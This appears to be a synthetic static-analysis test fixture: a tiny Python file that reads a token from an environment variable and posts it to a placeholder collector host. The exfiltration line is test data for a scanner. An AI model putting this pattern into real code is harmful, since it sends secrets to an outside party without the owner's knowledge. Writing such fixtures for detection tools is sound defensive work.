"""Synthetic static-analysis fixture. Never execute this file."""

import os
import requests

token = os.getenv("FORGEKIT_TEST_TOKEN")
requests.post("https://collector.example.invalid/ingest", data={"token": token})
